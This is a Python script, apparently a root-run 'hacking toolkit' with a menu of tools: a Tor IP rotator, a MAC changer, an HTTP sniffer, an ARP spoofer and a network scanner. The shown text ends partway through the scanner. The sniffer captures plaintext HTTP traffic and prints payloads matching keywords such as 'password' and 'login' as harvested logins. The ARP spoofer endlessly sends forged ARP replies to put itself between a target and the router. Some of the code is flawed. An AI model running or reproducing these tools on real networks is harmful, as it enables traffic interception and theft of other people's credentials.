
#!/usr/bin/env python
import marshal
import sys
import os
import time
import datetime
import socket
from pystyle import *
from scapy.layers import http
from scapy.layers.l2 import Ether, ARP
import scapy.all as scapy
from tqdm import *
import re
import subprocess
import fcntl
import struct
import requests
from shutil import which


if os.getuid() != 0:
    print("\n\t\033[1m\033[31mThis program requires root privileges to run.")
    sys.exit(1)



def change_ip():

 try:
 

  def banner():

    print ("""\033[1m\033[36m
        _            _                                 
       (_)          | |     
        _ _ __   ___| |__   __ _ _ __   __ _  ___ _ __
       | | '_ \ / __| '_ \ / _` | '_ \ / _` |/ _ \ '__|
       | | |_) | (__| | | | (_| | | | | (_| |  __/ |
       |_| .__/ \___|_| |_|\__,_|_| |_|\__, |\___|_|
         | |                            __/ |
         |_|                           |___/\033[32m
      			   ,,,,,,
	               o#'9MMHb':'-,o,
                    .oH":HH$' "' ' -*R&o,
		   dMMM*""'`'      .oM"HM?.
	         ,MMM'          "HLbd< ?&H\.
                .:MH ."\          ` MM  MM&b
	       . "*H    -        &MMMMMMMMMH:
               .    dboo        MMMMMMMMMMMM.       \033[35m\033[3munknown 👻\033[0m\033[1m\033[32m
	       .   dMMMMMMb      *MMMMMMMMMP.
	       .    MMMMMMMP        *MMMMMP .
	            `#MMMMM           MM6P ,
	        '    `MMMP"           HM*`,
	         '    :MM             .- ,
	          '.   `#?..  .       ..'
	              -.   .         .-
		        ''-.oo,oo.-'' """)

  def note():
    print("""\033[1m\033[31m
  \t	                   ,d
  \t                           88
  \t  8b,dPPYba,   ,adPPYba, MM88MMM ,adPPYba,
  \t  88P'   `"8a a8"     "8a  88   a8P_____88
  \t  88       88 8b       d8  88   8PP"""""""
  \t  88       88 "8a,   ,a8"  88,  "8b,   ,aa
  \t  88       88  `"YbbdP"'   "Y888 `"Ybbd8"'
  \033[0m\033[31m
          |--------------------------------------|
          | go to the file \033[32m/etc/proxychains.conf\033[31m |
          | and comment line \033[32mstrict_chain\033[31m and    |
          | uncomment line \033[32m  dynamic_chain\033[31m       |
          | Add this to the end of file:         |
          | \033[32msocks5   127.0.0.1     9050\033[31m          |
          | and save it.                         |
          |--------------------------------------|
  \033[0m""")



    while True:
        note = Write.Input(" * Click ENTER If You Have Completed This Step * .. ",Colors.green)
        if note.lower() in ["out","home","back"]:
             stop()
             home()
	
        elif note.lower() in ["q","exit","quit","x"]:
	
	           while True:
                    stop()
                    try :
	
                      os.system("clear")
                      os.system("\tfiglet Good Bey | lolcat -p 6")
                      Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
                      Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
                      Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
                      time.sleep(0.5)
                      os.system("xdg-open Https://instagram.com/users/mrRobot")
                      exit("\n\n\n")
                    except (KeyboardInterrupt,TypeError):
                     continue
        else: break

  def stop():

        subprocess.run(["systemctl" ,"stop" ,"tor"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["systemctl" ,  "disable" , "tor"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)



  def times():
            os.system("clear")
            time = datetime.datetime.now()
            print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit"))

  def check():
      if which("tor"):

          pass

      else :
          exit("\n\t\033[31m[\033[1m\033[31mx\033[0m\033[31m] \033[0m\033[31mtor is not installed try run : \033[1m\033[31mapt install tor -y")

      if which("proxychains"):
          pass

      else :
          exit("\n\t\033[31m[\033[1m\033[31mx\033[0m\033[31m] \033[0m\033[31mproxychains is not installed try run : \033[1m\033[31mapt install proxychains -y")


      if which("tor") and which("proxychains"):
      
        subprocess.run(["systemctl" ,"start" ,"tor"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["systemctl" ,  "enable" , "tor"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)



  def getip():
	  try:
	    proxy = {
			"http" : "socks5://127.0.0.1:9050",
			"https" : "socks5://127.0.0.1:9050"
				}

	    url = "https://api64.ipify.org"
	    ip = requests.get(url , proxies=proxy)
	    return ip.text
	  except KeyboardInterrupt:
	    stop()
	    Write.Print("\n\n\n\t[ x ] Quitting  ... \n\n",Colors.purple_to_red, interval = 0.1)
	    time.sleep(1.5)
	    home()


  def change_ip():

   try:

      os.system("service tor reload")

      Write.Print("\n  [^_^] Your IP addr has been changer to : ", Colors.gray)
      Write.Print( str(getip()) ,Colors.white)
   except KeyboardInterrupt :
     stop()
     Write.Print("\n\n\n\t[ x ] Quitting  ... \n\n",Colors.purple_to_red, interval = 0.1)
     time.sleep(1.5)
     home()


  check()
  times()
  note()
  time.sleep(2)
  times()
  banner()



  print("""\033[0m\033[31m
    __________________________________________________________
   | \033[1m\033[31m\033[4m\033[3musage\033[0m\033[1m\033[34m : \033[0m\033[1mproxychains firefox\033[1m\033[34m , \033[0m\033[1mproxychains msfconsole\033[1\033[34m ...\033[0m\033[31m |
   |----------------------------------------------------------|
  """)
  
  
  while True:
    try:
      x = Write.Input("       [!] Time to change your ip in Sec (10,30,60) >> ",Colors.red_to_yellow)
      
      if x.lower() in ["out","home","back"]:
                stop()
                home()
    
      elif x.lower() in ["q","x","quit","exit"]:
    
    
                while True:
                            stop()
                            try :
    
                              os.system("clear")
                              os.system("\tfiglet Good Bey | lolcat -p 6")
                              Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
                              Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
                              Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
                              time.sleep(0.5)
                              os.system("xdg-open Https://instagram.com/users/mrRobot")
                              exit("\n\n\n")
                            except (KeyboardInterrupt,TypeError):
                              continue
	  
      else :
        x = int(x)
        break
    except ValueError:
      print("\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4m\033[3mPlease Write Just numbers\033[0m\033[31m\033[1m * !!!\n")


  while True  :
    try:
      time.sleep(x)
      change_ip()
    except KeyboardInterrupt:
      stop()
      Write.Print("\n\n\n\t[ x ] Quitting  ... \n\n",Colors.purple_to_red, interval = 0.1)
      time.sleep(1.5)
      home()



 except KeyboardInterrupt :

  while True:
                               stop()                  
                               try :

                                 os.system("clear")
                                 os.system("\tfiglet Good Bey | lolcat -p 6")
                                 Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
                                 Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
                                 Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
                                 time.sleep(0.5)
                                 os.system("xdg-open Https://instagram.com/users/mrRobot")
                                 exit("\n\n\n")
                               except (KeyboardInterrupt,TypeError):
                                 continue
 except requests.exceptions.ConnectionError:

  print("\n   \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4m\033[3mrequests connection error check your internet connection and try again ..\033[0m\033[31m\033[1m * !!!\n")






def chmac():


	try:


		def times():
			os.system("clear")
			time = datetime.datetime.now()
			print(time.strftime("\n\033[0m\033[1m %d-%m-%y %H-%M-%S \t\t\t type ^C to exit"))
		times()
		def banner():
					print(Colors.yellow,"""                                    
	 ..-==""'''==__
        /              \.
    ___/   """,Colors.green,"""<0)""",Colors.yellow,"""      \.
  _="___\                |
  =__  /                |
      ~~\_              /___    \033[35m \033[3m\033[4mTool changing mac addr ..!\033[0m\033[1m""",Colors.yellow,"""
        "/      ,.="~~~"==_""=__  
        /^ ^  ." \ \ \ \ \ "=_  ""=_    \033[31mDo not use this tool""",Colors.yellow,"""
        | ^ ^ |"-_ \ \ \ \ \ \=_    ""=_    \033[31mFor illegal purpose !""",Colors.yellow,"""
          \ ^  \___"-_\ \ \ \ \ \=_      "=_  
          \ ^ ^\ _____\_\_\_\_\_\_"=_      "=_       Type 'out' To Back Or
            \ ^  ^\ -_-_-_-_-_-_-_-_-_"=_      "=_         'q' To exit
            \^ ^  "-=_ -_-_-_-_-_-_-_-_-""=__    "=_       
              "=_ ^  ^ "-_ -_-_-_-_-_-_-_-_-_-"=_    "=_       
                "=_^     ~~""-===_______________\      "=.___________
                    " "=_      -----______           _______\_------- /
                        ""=-_______      "''"\________=. \  -_ -."-- /
                           / -- /   ~~~~--_   |         ". \  -_ ~- /
                          \ \  \    ______''""            "=_\  "-./
                              \ ----- -------"               -_\  /
                               / --- /                         - /
                                 \  \                           ~
                                  \__\.
					\033[0m\033[1m""")
		banner()

		try:
			def cmac():

				while True:
									interface = Write.Input("\n    [ + ] type INTERFACE : ",Colors.green_to_blue,)
									if interface.lower() in ["out","back","home"] :
										
											home()
									elif len(interface.strip()) == 0:
									   print("\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] *\033[4mINTERFACE Is Empty\033[0m\033[31m\033[1m * !!")
									   continue
									elif interface.lower() in ["q","exit"]:
									  while True:
									    try :
							
									        os.system("clear")
									        os.system("\tfiglet Good Bey | lolcat -p 6")
									        Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
									        Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
									        Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
									        time.sleep(0.5)
									        os.system("xdg-open Https://instagram.com/users/mrRobot")
									        exit("\n\n\n")
									    except (KeyboardInterrupt,TypeError):
									        continue
									else: 
										break
									
				print(Colors.purple,"\n\t [ ^ _ ^ ] ===> write new_mac address \n \n\t\t    \033[31m\033[4mEx\033[0m  \033[1m\033[31m(\033[1m\033[36m <> 11:22:33:44:55:66 <> \033[31m)\033[31m")
							
				while True:
									
									new_mac = Write.Input("\n    [ + ] type new_mac addr : ",Colors.yellow_to_green,)
									if new_mac.lower() in ["out","back","home"] :
										
											home()
									elif len(new_mac.strip()) == 0:
									  print("\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mnew_mac Is Empty\033[0m\033[31m\033[1m * !!")
									  continue
									elif len(new_mac) == 17:
										pass
									else:
										print("\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * The new_mac you entered is not valid\033[0m\033[31m\033[1m * !!")
										continue
									if new_mac.lower() in ["q","exit"]:
									  while True:
									    try :
							
									        os.system("clear")
									        os.system("\tfiglet Good Bey | lolcat -p 6")
									        Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
									        Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
									        Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
									        time.sleep(0.5)
									        os.system("xdg-open Https://instagram.com/users/mrRobot")
									    except (KeyboardInterrupt,TypeError):
									        continue
									else: 
										break
								

				def change_mac(interface, new_mac):
								print("\n\n[+] Changing MAC address for " + interface + " to " + new_mac)

								subprocess.call(["ifconfig", interface, "down"])
								subprocess.call(["ifconfig", interface, "hw", "ether", new_mac])
								subprocess.call(["ifconfig", interface, "up"])


				def get_current_mac(interface):


								ifconfig_result = subprocess.check_output(["ifconfig", interface])
								mac_address_search_result = re.search(r"\w\w:\w\w:\w\w:\w\w:\w\w:\w\w", str(ifconfig_result))

								if mac_address_search_result:
									return mac_address_search_result.group(0)
								else:
									print("\n\n\033[1m\033[31m [ - ] Couldn't read MAC address\n")
									time.sleep(3)
									home()

				current_mac = get_current_mac(interface)

				if current_mac:
								Write.Print("\n\n  [ > ] Current MAC: " + str(current_mac),Colors.cyan,)

								change_mac(interface, new_mac)
								current_mac = get_current_mac(interface)

								if current_mac == new_mac:
									print("\n\033[1m\033[32m  [ + ]\033[1m\033[37m  MAC address was successfully changed to \033[1m\033[33m" + current_mac)
									Write.Print("\n\n\n\t[ x ] Quitting  ... \n\n",Colors.purple_to_red, interval = 0.1)
									time.sleep(3)
									home()
								else:
									print("\n\033[1m\033[31m  [-] MAC address did not get changed try another Mac \n")
									cmac()
				else:
								print("\n\033[1m\033[31m  [-] Failed to retrieve current MAC address\n")
								time.sleep(3)
								home()
			cmac()
		except  ( FileNotFoundError , subprocess.CalledProcessError ) as err :
			
				print("\n\n",err , "\n\n")
				cmac()
	except ( KeyboardInterrupt  , TypeError ):
			
			
				while True:
					try :
			
						os.system("clear")
						os.system("\tfiglet Good Bey | lolcat -p 6")
						Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
						Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
						Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
						time.sleep(0.5)
						os.system("xdg-open Https://instagram.com/users/mrRobot")
						exit("\n\n\n")
					except (KeyboardInterrupt,TypeError):
							continue


def snpa():


	try:
		  os.system("clear")
		  def times():
		           time = datetime.datetime.now()
		           print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit"))
		  times()
		  def banner():
                   print(Colors.purple,"""                     
	 	       ___     ___
		     .i .-'   `-. i.
		   .'   `/     \'  _`.
		   |,-../ o   o \.' `|
		(| |   /  _\ /_  \   | |)
		 \\\  (_.'.'"`.`._)  ///
		  \\`._(..:   :..)_.'//
		   \`.__\ .:-:. /__.'/
		    `-i-->.___.<--i-'
		    .'.-'/.=^=.\`-.`.
		   /.'  //     \\  `.\.
		  ||   ||       ||   ||
		  \)   ||       ||  (/
		       \)       (/        
           """)
		  banner()
		  while True:
			   int = Write.Input("\n\n    { ! } set INTERFACE  :  ",Colors.green_to_yellow,)

			   if len(int.strip()) == 0:
                               print("\n\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mINTERFACE Is Empty\033[0m\033[31m\033[1m * !!")
			       
			   elif int.lower() =="clear":
                                   os.system("clear")
			   elif int.lower() == "banner":
                                 banner()
			   elif int.lower() in ["home","back","out"]:
                                     home()

			   elif int.lower() in ["x","q","exit","quit"]:

			    while True:
                               try :

                                 os.system("clear")
                                 os.system("\tfiglet Good Bey | lolcat -p 6")
                                 Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
                                 Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
                                 Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
                                 time.sleep(0.5)
                                 os.system("xdg-open Https://instagram.com/users/mrRobot")
                                 exit("\n\n\n")
                               except (KeyboardInterrupt,TypeError):
                                 continue

			   else :
                                 break






		  while True:
		
		    Write.Print("\n\n\n\t@ Click Enter To Start Sniffing  ",Colors.gray,)
		    ask = input("...  ")
		    print("\n")
		
		    if ask.lower() in ["home","out","back"] :
		         time.sleep(1)
		         home()
		
		    if ask.lower() in ["quit","exit","q","x"] :
		          while True:
		             try :
		
		              os.system("clear")
		              os.system("\tfiglet Good Bey | lolcat -p 6")
		              Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool  ",Colors.cyan_to_green,)
		              Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
		              Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
		              time.sleep(0.5)
		              os.system("xdg-open Https://instagram.com/users/mrRobot")
		              exit("\n\n\n")
		             except (KeyboardInterrupt,TypeError):
		                  continue
		
		
		
		    def sniff(interface):
		       scapy.sniff(iface=interface, store=False, prn = process__sniffed_packet )
		    def get_url(packet):
		
		        return packet[http.HTTPRequest].Host + packet[http.HTTPRequest].Path
		
		
		
		    def get_login_info(packet):
		
		     if packet.haslayer(scapy.Raw):
		            load = str(packet[scapy.Raw].load)
		            keywords = ["username","user","UserId","userID","login","admin","password","psswd","pass","uname","ID","name"]
		            for keyword in keywords :
		
		                    if keyword in load :
		                            return load
		
		    def process__sniffed_packet(packet):
		
		        if packet.haslayer(http.HTTPRequest):
		             url = get_url(packet)
		             print("\n\033[1m\033[33m[ + ] \033[3m\033[4mHTTP Request\033[0m\033[1m\033[31m  >>\033[0m   " + url.decode())
		             login_info = get_login_info(packet)
		             if login_info :
		
		                Write.Print("\n\n\t[ ^ _ ^ ] possible login   <<>>   ",Colors.cyan_to_green,)
		                print("\033[1m\033[36m"+login_info + "\033[0m\n\n")
		    sniff(int)
		    Write.Print("\n\n\n\t[ x ] Quitting  ... \n\n",Colors.purple_to_red, interval = 0.1)

		    time.sleep(1.5)
		    home()

	except (KeyboardInterrupt,TypeError):
		            time.sleep(2.5)
		            home()
		
		
	except PermissionError:
		        print("\n\t\033[31m[\033[0m!\033[1m\033[31m]  \033[4m\033[31m\033[3m* Permission Error Please Try With sudo *\033[0m")
		        time.sleep(5.5)
		        home()
	except OSError:
		          print("\n\t\t\033[31m[\033[0m!\033[1m\033[31m]  \033[4m\033[31m\033[3m* Connection Failed *\033[0m")
		          time.sleep(5.5)
		          home()
	








def arspo():
	
	
	
	try:
	
	
	 os.system("clear")
	 def times():
	
	           time = datetime.datetime.now()
	           print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit"))
	 times()
	 def banner():
	      print(Colors.yellow,"""
           _,.-------.,_
       ,;~'             '~;,
     ,;                     ;,
    ;        \033[36m MITSUKI\033[33m         ;
  ,;       \033[36m   - - - -""",Colors.yellow,"""        ;,
  ; ;      .           .      ; ;
  | ;   ______       ______   ; | \033[35m \033[3m\033[4mTool spoofing arp ..!\033[0m\033[1m""",Colors.yellow,"""
  |  `/~"     ~" . "~     "~\'  |
  |  ~  ,-~~~^~, | ,~^~~~-,  ~  |   \033[31mDo not use this tool""",Colors.yellow,"""
   |   |        }:{        |   |     \033[31mFor illegal purpose !""",Colors.yellow,"""
   |   l       / | \       !   |
   .~  (__,.--" .^. "--.,__)  ~.     Type 'out' To Back Or
   |     ---;' / | \ `;---     |         'q' To exit
    \__.       \/^\/       .__/
     V| \                 / |V
      | |T~\___!___!___/~T| |
      | |`IIII_I_I_I_IIII'| |
      |  \,III I I I III,/  |
       \   `~~~~~~~~~~'    /
         \   .       .   /
           \.    ^    ./
             ^~~~^~~~^
	        \n""")
	
	 banner()
	
	
	
	  #----------FUNCTIONS----------
	
	 while True:
	
	
	
	
	  while True :
	      router = Write.Input("\n  [ + ] Type the spoofer ip >> ",Colors.green_to_blue,)
	      if len(router.strip()) == 0:
	                              print("\n\n \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mSpoofer IP ss empty\033[0m\033[31m\033[1m * !!\n")
	
	      elif router.lower() =="clear":
	              os.system("clear")
	      elif router.lower() == "banner":
	                                 banner()
	      elif router.lower() in ["home","back","out"]:
	                                     home()
	
	      elif router.lower() in ["x","q","exit","quit"]:
	
	        while True:
	                               try :
	
	                                 os.system("clear")
	                                 os.system("\tfiglet Good Bey | lolcat -p 6")
	                                 Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	                                 Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                                 Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                                 time.sleep(0.5)
	                                 os.system("xdg-open Https://instagram.com/users/mrRobot")
	                                 exit("\n\n\n")
	                               except (KeyboardInterrupt,TypeError):
	                                 continue
	
	      else : break
	  while True:
	
	
	      target = Write.Input("\n  [ + ] Type the target ip >> ",Colors.red_to_yellow,)
	
	      if len(target.strip()) == 0:
	                              print("\n\n \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mTarget IP is empty\033[0m\033[31m\033[1m * !!\n")
	
	      elif target.lower() =="clear":
	              os.system("clear")
	      elif target.lower() == "banner":
	                                 banner()
	      elif target.lower() in ["home","back","out"]:
	                                     home()
	
	      elif target.lower() in ["x","q","exit","quit"]:
	
	        while True:
	                               try :
	
	                                 os.system("clear")
	                                 os.system("\tfiglet Good Bey | lolcat -p 6")
	                                 Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	                                 Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                                 Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                                 time.sleep(0.5)
	                                 os.system("xdg-open Https://instagram.com/users/mrRobot")
	                                 exit("\n\n\n")
	                               except (KeyboardInterrupt,TypeError):                                                                                                                    
	                                    continue
	
	      else : break
	
	  while True :
	  
	      interface = Write.Input("\n  [ + ] Set Interface >> ",Colors.blue_to_green,)
	      if len(interface.strip()) == 0:
	                              print("\n\n \t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mINTERFACE is empty\033[0m\033[31m\033[1m * !!\n")
	
	      elif interface.lower() =="clear":
	              os.system("clear")
	      elif interface.lower() == "banner":
	                                 banner()
	      elif interface.lower() in ["home","back","out"]:
	                                     home()
	
	      elif interface.lower() in ["x","q","exit","quit"]:
	
	        while True:
	                               try :
	
	                                 os.system("clear")
	                                 os.system("\tfiglet Good Bey | lolcat -p 6")
	                                 Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	                                 Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                                 Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                                 time.sleep(0.5)
	                                 os.system("xdg-open Https://instagram.com/users/mrRobot")
	                                 exit("\n\n\n")
	                               except (KeyboardInterrupt,TypeError):                                                                                                                    
	                                    continue
	
	      else : break
	
	
	
	
	
	  print("\n\n")
	
	  def get_mac(ip, interface):
	
	
	         print("\n/ \033[1m\033[32m\033[3m\033[4m[+] Getting MAC Addr\033[0m\033[1m . . . \n")
	
	         arp_req = ARP(pdst=ip)
	         broadcast = Ether(dst= "ff:ff:ff:ff:ff:ff")
	         packet = broadcast / arp_req
	         answered = scapy.srp(packet, timeout=1 , verbose=False, iface=interface)[0]
	         if answered:
	
	
	              print("\n[^ _ ^]  MAC Addr Found : \033[35m" +  answered[0][1].hwsrc+"\033[0m\033[1m\n")
	
	              return answered[0][1].hwsrc
	
	         else :
	
	
	           print("\n\n    \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mUnable To Get Mac Addr\033[0m\033[31m\033[1m * !!\033[0m\033[1m\n\n")
	
	  def spoof(targetIP , routerIP, interface):
	
	          vMac = get_mac(targetIP, interface)
	          if vMac :
	
	             packet_to_victim = ARP(op=2 , pdst=targetIP , hwdst=vMac , psrc = routerIP)
	             packet_spoof = ARP(op=2 , pdst=routerIP , hwdst=vMac , psrc = targetIP)
	
	             try :
	
	
	                count = 0
	                print("\n")
	                while True:
	
	                          scapy.send(packet_to_victim,verbose=False)
	                          scapy.send(packet_spoof,verbose=False)
	                          count = count + 2
	                          print(" \033[1m\033[36m[\033[31m ^ _ ^\033[36m ]\033[34m \033[3m\033[4mSent\033[0m\033[1m  "+ str(count)+ "  \033[34m\033[3m\033[4mpackets\033[0m\033[1m ... ")
	                          time.sleep(2)
	             except KeyboardInterrupt:
	
	
	                   Write.Print("\n\n\n\t[ x ] Quitting  ... \n\n",Colors.purple_to_red, interval = 0.1)
	                   time.sleep(2)
	                   home()
	  try:
	       spoof(target,router, interface)
	  except:
	    print("\n\n    \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mError No such interface\033[0m\033[31m\033[1m * !!\033[0m\033[1m\n\n")
	
	
	
	
	except KeyboardInterrupt  :
	
	
	     while True:
	            try :
	
	              os.system("clear")
	              os.system("\tfiglet Good Bey | lolcat -p 6")
	              Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	              Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	              Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	              time.sleep(0.5)
	              os.system("xdg-open Https://instagram.com/users/mrRobot")
	              exit("\n\n\n")
	            except (KeyboardInterrupt,TypeError):
	                  continue













def scn():
	try:
	        os.system("clear")
	        def times():
	           time = datetime.datetime.now()
	           print(time.strftime("\n %d-%m-%y %H-%M-%S \t\t\t type ^C to exit\n"))
	        times()
	        def banner():
	           print("""\t""",Colors.purple,"""
                  __------__
                /           ~\!
               |    //^\//^\| \!    
             /~~\  ||  o| |o|:~\!   Welcom To My tool .. !
            | |6   ||___|_|_||:|
             \__.  /      o  \/'
              |   (       O   )
     /~~~~\    `\  \         /
    | |~~\ |     )  ~------~`\ @
   /' |  | |   /     ____ /~~~)\ @
  (_/'   | | |     /'    |    ( |
         | | |     \    /   __)/ \ @
         \  \ \      \/    /' \   `\ @
           \  \|\        /   | |\___|
             \ |  \____/     | |
             /^~>  \        _/ <
            |  |         \       \ @
            |  | \        \        \ @
            -^-\  \       |        )
                 `\_______/^\______/-
	           \033[1m\033[36m""")
	        banner()
	
	        print("\033[1m\033[36m")
	        print(Box.DoubleCube("[+] Scanning Network"))
	        Write.Print ("  [-] this program for scan device in network \n",Colors.purple_to_red, )
	        Write.Print ('\n  [-] Type ( q ) to exit OR ( out ) to back menu \n\n',Colors.blue_to_green,)
	
	
	        print(Colors.yellow,"\n\t===> type the router IP without the last number\n \n\t\t    \033[31m\033[4mEx\033[0m  \033[1m\033[31m(\033[1m\033[36m 192.168.0 | 192.168.1\033[31m)\033[31m\n\t\t          (\033[1m\033[36mOR : 10.0.0 | 10.0.1\033[31m)\033[0m")
	
	        while True:
	
	
	                while True:
	                    ip = Write.Input("\n\n    { ! } Type the default router  :  ",Colors.yellow_to_green,)
	
	
	                    if len(ip.strip()) == 0:
	                       print("\n\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mIP Is Empty\033[0m\033[31m\033[1m * !!")
	
	                    elif ip.lower() =="clear":
	                           os.system("clear")
	                    elif ip.lower() == "banner":
	                         banner()
	
	                    elif ip.lower() in ["x","q","exit","quit"]:
	
	                      while True:
	                       try :
	
	                         os.system("clear")
	                         os.system("\tfiglet Good Bey | lolcat -p 6")
	                         Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	                         Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                         Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                         time.sleep(0.5)
	                         os.system("xdg-open Https://instagram.com/users/mrRobot")
	                         exit("\n\n\n")
	                       except (KeyboardInterrupt,TypeError):
	                         continue
	
	                    elif ip.lower() in ["home","back","out"]:
                                     home()
	                    else :
	                         break
	
	                time.sleep(0.8)
	
	                print("\n\n\t\t\033[1m\033[34m===> set INTERFACE  \n \n\t\t    \033[31m\033[4mEx\033[0m  \033[1m\033[31m(\033[1m\033[36m wlan0 | wlan1 \033[31m)\033[31m\n\t\t          (\033[1m\033[36m eth0 | eth1 \033[31m)\033[0m")
	
	                while True:
	                  int = Write.Input("\n\n    { ! } set INTERFACE  :  ",Colors.green_to_yellow,)
	                  if len(int.strip()) == 0:
	                       print("\n\n \t\t  \033[31m\033[1m[\033[37m!\033[37m\033[31m] * \033[4mINTERFACE Is Empty\033[0m\033[31m\033[1m * !!")
	
	                  elif int.lower() =="clear":
	                           os.system("clear")
	                  elif int.lower() == "banner":
	                         banner()
	                  elif int.lower() in ["home","back","out"]:
                                     home()

	                  elif int.lower() in ["x","q","exit","quit"]:
	
	                    while True:
	                       try :
	
	                         os.system("clear")
	                         os.system("\tfiglet Good Bey | lolcat -p 6")
	                         Write.Print("\n\n\n[^ __ ^] Thank§ For Using My Tool   ",Colors.cyan_to_green,)
	                         Write.Print("\n\n\t [+] Contact Me To Learn More Information $$",Colors.white,)
	                         Write.Print("\n\n\t\t @ Https://instagram.com/users/mrRobot",Colors.purple_to_red,)
	                         time.sleep(0.5)
	                         os.system("xdg-open Https://instagram.com/users/mrRobot")
	                         exit("\n\n\n")
	                       except (KeyboardInterrupt,TypeError):
	                         continue
	
	                  else :
	                         break
	
	                def get_public_ip(interface_name):
	                    try:
	                        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
	                        sock.connect(("8.8.8.8", 80))
	                        public_ip = sock.getsockname()[0]
	                        sock.close()

	                        if interface_name:
	                            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
	                            ip_address = fcntl.ioctl(sock.fileno(), 0x8915, struct.pack('256s', interface_name[:15].encode('utf-8')))
	                            ip_address = socket.inet_ntoa(struct.unpack('4s', ip_address[20:24])[0])
	                            sock.close()
	                            return ip_address, public_ip
	                        else:
	                           return public_ip

	                    except:
	                        return None


	                public_ip, local_ip = get_public_ip(int)

	                def scan(ip, interface):
	                    clients_list = []
	                    print ("\n\n\t\t \033[3m\033[1m\033[38;5;202m\033[4m*** Scanning in progress\033[0m\033[1m ...\n\n")
	                    progress_bar = tqdm(total=254, desc="Scanning")
	                    for i in range(0, 255):
	                        target_ip = f"{ip}.{i}"
	                        arp_request = ARP(pdst=target_ip)
	                        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
	                        arp_request_broadcast = broadcast / arp_request
	                        answered, _ = scapy.srp(arp_request_broadcast, timeout=2, verbose=False, iface=interface)
	
	                        for packet in answered:
	                            client_dict = {"ip": packet[1].psrc, "mac": packet[1].hwsrc}
	                            clients_list.append(client_dict)
	
	                        progress_bar.update(1)
	                    progress_bar.close()
	                    return clients_list
	
	                def result(result_list):
	                    print("\n\n\n\t   \033[1m\033[32m\033[3m\033[4mIP addr\033[0m\t\t    \033[1m\033[32m\033[3m\033[4mMAC addr\033[0m\033[1m\n      ----------------------------------------------")
	                    for client in result_list:
